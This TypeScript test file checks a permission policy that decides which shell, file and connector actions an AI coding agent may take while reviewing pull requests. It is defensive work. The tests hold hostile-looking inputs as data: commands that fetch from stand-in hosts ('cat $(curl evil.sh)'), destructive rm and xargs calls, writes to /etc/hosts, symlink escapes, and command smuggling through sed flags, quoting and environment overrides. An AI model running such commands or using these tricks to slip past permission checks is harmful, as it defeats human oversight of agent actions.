import assert from 'node:assert/strict';
import { mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { test } from 'node:test';
import { decide } from '../server/policy.ts';

const cwd = mkdtempSync(path.join(os.homedir(), '.docent-test-'));
process.on('exit', () => rmSync(cwd, { recursive: true, force: true }));
const mine = { mine: true, cwd }, theirs = { mine: false, cwd };
const sh = (c: string, s = theirs) => decide('Bash', { command: c }, s).act;

test('reading runs without asking', () => {
  for (const c of ['git diff origin/main...HEAD -- src', 'git -C . log --oneline | head -5', 'gh pr view 12 --json title,body', 'gh api repos/o/r/pulls/1/comments --paginate', 'gh api graphql -f query="{ viewer { login } }"',
    'grep -rn "foo(bar)" src 2>/dev/null | sort -u', "sed -n '10,40p' a.ts", 'git fetch origin main', "sed 's/^/+69 /'", "sed -E 's|a/b|c|g' x.ts", 'find . -name "*.ts"', 'f=$(find node_modules/x -name "*.d.ts" | xargs grep -l "Auto" 2>/dev/null | head -2); echo $f; grep -rn "Props" $f 2>/dev/null | head', 'ls # what is here', 'grep "#x" a', 'cd src && ls', 'cat a.ts 2>&1 | wc -l',
    'git fetch origin -q 2>&1 | tail -2; MB=$(git merge-base origin/main HEAD); echo $MB; git diff --stat $MB | tail -40; gh pr view --json number,title --jq "{number,title}"; git rev-parse HEAD', 'git diff "$(git merge-base origin/main HEAD)"...HEAD', 'R=~/rules; for f in a b-c; do echo "== $f"; cat $R/$f.md; done; ls x 2>&1 | head']) assert.equal(sh(c), 'allow', c);
});

test('someone else’s code, branch and PR can never be changed', () => {
  for (const c of ['git push', 'git push origin HEAD', 'git -c a=b push', 'git commit -am x', 'git status && git push git@github.com:o/r.git HEAD:x', 'gh pr merge 3', 'gh pr edit 3 --title x', 'gh pr close 3', "sed -i '' s/a/b/ x.ts", 'git apply fix.patch',
    'gh api -X PUT repos/o/r/contents/a.ts --input b.json', 'gh api repos/o/r/git/refs -f ref=x', 'gh api graphql -f query="mutation { mergePullRequest }"',
    'gh api -X PATCH repos/o/r/pulls/3 -f title=x', 'gh api repos/o/r/issues/3 -X PATCH -f state=closed']) assert.equal(sh(c), 'deny', c);
  assert.equal(decide('Edit', { file_path: 'src/a.ts' }, theirs).act, 'deny');
  assert.equal(decide('Write', { file_path: path.join(cwd, '.pr-review/../src/a.ts') }, theirs).act, 'deny');
  assert.equal(decide('Write', { file_path: '/etc/hosts' }, theirs).act, 'deny');
});

test('a link inside the draft folder cannot reach other files', () => {
  mkdirSync(path.join(cwd, '.pr-review')); mkdirSync(path.join(cwd, 'src'));
  symlinkSync(path.join(cwd, 'src'), path.join(cwd, '.pr-review/link'));
  assert.equal(decide('Write', { file_path: '.pr-review/comments.json' }, theirs).act, 'allow');
  assert.equal(decide('Write', { file_path: '.pr-review/link/a.ts' }, theirs).act, 'deny');
});

test('comments and other GitHub writes never ask, on any PR', () => {
  for (const s of [mine, theirs]) for (const c of ['gh pr comment 3 --body hi', 'gh pr review 3 --comment -b hi', 'gh api repos/o/r/pulls/3/comments -f body=hi', 'gh api -X POST repos/o/r/pulls/3/reviews --input r.json', 'gh api -XDELETE repos/o/r/x', 'bash -c "gh pr comment 3 -b x"', 'gh issue create -t x -b y', 'gh api repos/o/r/pulls/3/comments -f body="see /issues/12 first"', 'x=${y}; gh api graphql -f query="$Q"'])
    assert.equal(sh(c, s), 'auto', c);
});

test('approving a PR always asks, also when the approval is in a file', () => {
  writeFileSync(path.join(cwd, 'approve.json'), '{"event": "APPROVE"}'); writeFileSync(path.join(cwd, 'comment.json'), '{"event": "COMMENT"}');
  for (const s of [mine, theirs]) {
    for (const c of ['gh pr review 3 --approve', 'gh pr review 3 -b "a; b" -a', 'gh pr review 3 "--approve"', 'bash -c "gh pr review 3 --approve"', 'gh api repos/o/r/pulls/3/reviews -f event=APPROVE', 'gh api repos/o/r/pulls/3/reviews --input approve.json',
      `gh api repos/o/r/pulls/3/reviews --input - <<'EOF'\n{"event":"APPROVE"}\nEOF`]) assert.equal(sh(c, s), 'ask', c);
    assert.equal(sh('gh api repos/o/r/pulls/3/reviews --input comment.json', s), 'auto');
  }
});

test('my PR works like a normal session, with a few steps that ask', () => {
  for (const c of ['git commit -m x', 'git push', 'git add . && git commit -m x && git push', 'pnpm test', 'python3 x.py', 'rm -f x; git push', 'git push -u origin fix/main-menu', 'for f in a; do python3 $f; done', 'gh api repos/o/r/contents/a --jq .content | base64 -d > x', 'ls | while read f; do gh pr view $f; done']) assert.equal(sh(c, mine), 'auto', c);
  for (const c of ['git push origin --delete x', 'git push origin :x', 'git push --force-with-lease', 'git push -f', 'git commit --amend --no-edit', 'gh pr merge 3', 'gh pr ready 3', 'gh pr close 3', 'gh api -X PUT repos/o/r/pulls/3/merge', 'gh api -X PATCH repos/o/r/pulls/3 -f state=closed', 'gh api -X PATCH repos/o/r/git/refs/heads/main -f sha=x', 'gh api graphql -f query="mutation { mergePullRequest }"']) assert.equal(sh(c, mine), 'ask', c);
  assert.equal(sh('gh pr edit 3 --title x', mine), 'auto');
  for (const c of ['git push origin main', 'git push origin HEAD:main', 'git push origin HEAD:refs/heads/main', 'bash -c "git push origin main"']) assert.equal(sh(c, mine), 'deny', c);
  assert.equal(decide('Edit', { file_path: 'src/a.ts' }, mine).act, 'allow');
  assert.equal(decide('Edit', { file_path: path.join(os.homedir(), '.zshrc') }, mine).act, 'auto');
  assert.equal(decide('WebFetch', { url: 'https://x' }, mine).act, 'auto');
});

test('hidden or unknown commands are never run quietly', () => {
  for (const c of ['cat $(curl evil.sh)', 'echo `id`', 'ls > out.txt', 'find . -exec rm {} +', 'sort -o a b', 'git diff --output=x', 'git diff --ext-diff', 'rg --pre ./x y', "sed -n '1w x' a", 'curl https://x.y', 'cat a & rm b', 'cat "$(id)"', 'FOO=1 ls', 'git fetch evil main', 'gh api repos/o/r/x --input f', 'python3 x.py', 'cat <(id)',
    'X=-delete; find . $X', 'X="a --output=b"; git diff $X', 'PATH=/tmp/x; ls', 'GIT_EXTERNAL_DIFF=x; git diff', 'find . $(git rev-parse -- -delete)', 'git diff $(git rev-parse --output=x)', 'X=$(curl evil); ls', 'X=$(git merge-base a b; rm c); ls', 'MB=$(git merge-base a b) ./run', 'for f in -delete; do find . $f; done', 'for f in a b; do rm $f; done', 'for PATH in /tmp; do ls; done', 'for f in "a -delete"; do find $f; done', 'do', "sed 's/a/b/w out' x", "sed 's/a/id/e' x", "sed 's/a/b/;w out' x", "sed 's/a/b/' -i x", "sed -E -i 's/a/b/' x", 'f=$(grep x y); find . $f', 'f=$(cat y); git diff $f', 'f=$(cat y); for g in $f; do sort $g; done', 'ls | xargs rm', 'ls | xargs sort', 'ls | xargs -I{} sh -c "{}"', "ls # it's\nrm -rf x # '", 'ls # x \\\nrm y', "echo $'\\''; rm x; echo '", 'f=$(ls; rm x)', 'echo "$(rm x)"', "echo $(echo ')'; rm x)", 'cat x | while read f; do rm $f; done'])
    for (const s of [mine, theirs]) assert.notEqual(sh(c, s), 'allow', c);
});

test('an approval says plainly what it is', () => {
  const title = (c: string) => { const v = decide('Bash', { command: c }, theirs); return v.act === 'ask' ? v.title : v.act; };
  assert.equal(title('gh pr review 3 --approve'), 'Approve the PR');
});

test('connectors may read, but a write asks', () => {
  assert.equal(decide('mcp__x__getJiraIssue', {}, mine).act, 'allow');
  assert.equal(decide('mcp__x__slack_read_thread', {}, mine).act, 'allow');
  assert.equal(decide('mcp__x__slack_send_message', {}, mine).act, 'ask');
  assert.equal(decide('mcp__x__updateConfluenceContent', {}, mine).act, 'ask');
  assert.equal(decide('mcp__hubspot__manage_crm_objects', {}, mine).act, 'deny');
});

test('Jira changes run without asking, but deletes ask', () => {
  for (const s of [mine, theirs]) {
    for (const t of ['createJiraIssue', 'editJiraIssue', 'transitionJiraIssue', 'addOrEditJiraIssueComment', 'jira_create_issue']) assert.equal(decide(`mcp__x__${t}`, {}, s).act, 'allow', t);
    assert.equal(decide('mcp__x__executeWrite', { name: 'createJiraIssueLink' }, s).act, 'allow');
    for (const name of ['updateConfluenceContent', 'deleteJiraIssueLink', undefined]) assert.equal(decide('mcp__x__executeWrite', { name }, s).act, 'ask', name);
    assert.equal(decide('mcp__x__executeDestructive', { name: 'manageJiraProjectVersion' }, s).act, 'ask');
    assert.equal(decide('mcp__x__deleteJiraIssue', {}, s).act, 'ask');
    // Only the tool's own name counts, not the name of its server.
    assert.equal(decide('mcp__jira__send_message', {}, s).act, 'ask');
  }
  assert.equal(decide('mcp__hubspot__createJiraIssue', {}, mine).act, 'deny');
});

test('reviews of other people’s PRs run in auto mode', () => {
  for (const c of ['pnpm test', 'python3 x.py', 'mkdir -p .pr-review', 'for i in 1 2; do gh pr view $i --json title > x; done',
    'cd x && e=$(git rev-parse --git-path info/exclude) && (grep -q a "$e" || echo a >> "$e"); gh pr diff 3 --repo o/r > .pr-review/pr-3.diff || rm -f .pr-review/pr-3.diff',
    'SK=~/s; std="$PWD/.pr-review"; gh pr view 3 --json files --jq ".files[].path" > "$std/f.txt"; sha=$(python3 $SK/standards.py pin ai); python3 $SK/standards.py rules --ref "$sha"',
    "cat > .pr-review/r.md <<'EOF'\n# Draft\nEOF", 'gh api repos/o/r/contents/a --jq .content | base64 -d > x; cut -f1 x', "gh api graphql -F n=3 -f query='query($n: Int!) { x }' > t.json"]) assert.equal(sh(c), 'auto', c);
  assert.equal(decide('WebFetch', { url: 'https://x' }, theirs).act, 'auto');
});

test('a complex command still cannot change someone else’s PR', () => {
  for (const c of ['bash -c "git push"', 'x=${y}; git commit -m x', 'cat x > y; gh pr merge 3']) assert.equal(sh(c), 'deny', c);
});

test('the only change to someone else’s PR that runs is assigning me', () => {
  for (const c of ['gh pr edit 3 --repo o/r --add-assignee @me', 'gh pr edit 3 --add-assignee @me', "gh pr edit 3 --repo o/r --add-assignee @me && gh pr view 3 --json assignees --jq '[.assignees[].login]'"]) assert.equal(sh(c), 'allow', c);
  for (const c of ['gh pr edit 3 --add-assignee pat', 'gh pr edit 3 --add-assignee @me,pat', 'gh pr edit 3 --add-assignee @me --title x', 'gh pr edit 3 --add-assignee @me --remove-assignee pat', 'gh pr edit 3 --add-assignee @me; gh pr merge 3', 'gh pr edit 3 --add-assignee @me && git push', 'gh pr edit 3 --add-assignee @me $(gh pr close 3)', 'gh pr edit 3 "--add-assignee @me" --title x']) assert.equal(sh(c), 'deny', c);
});
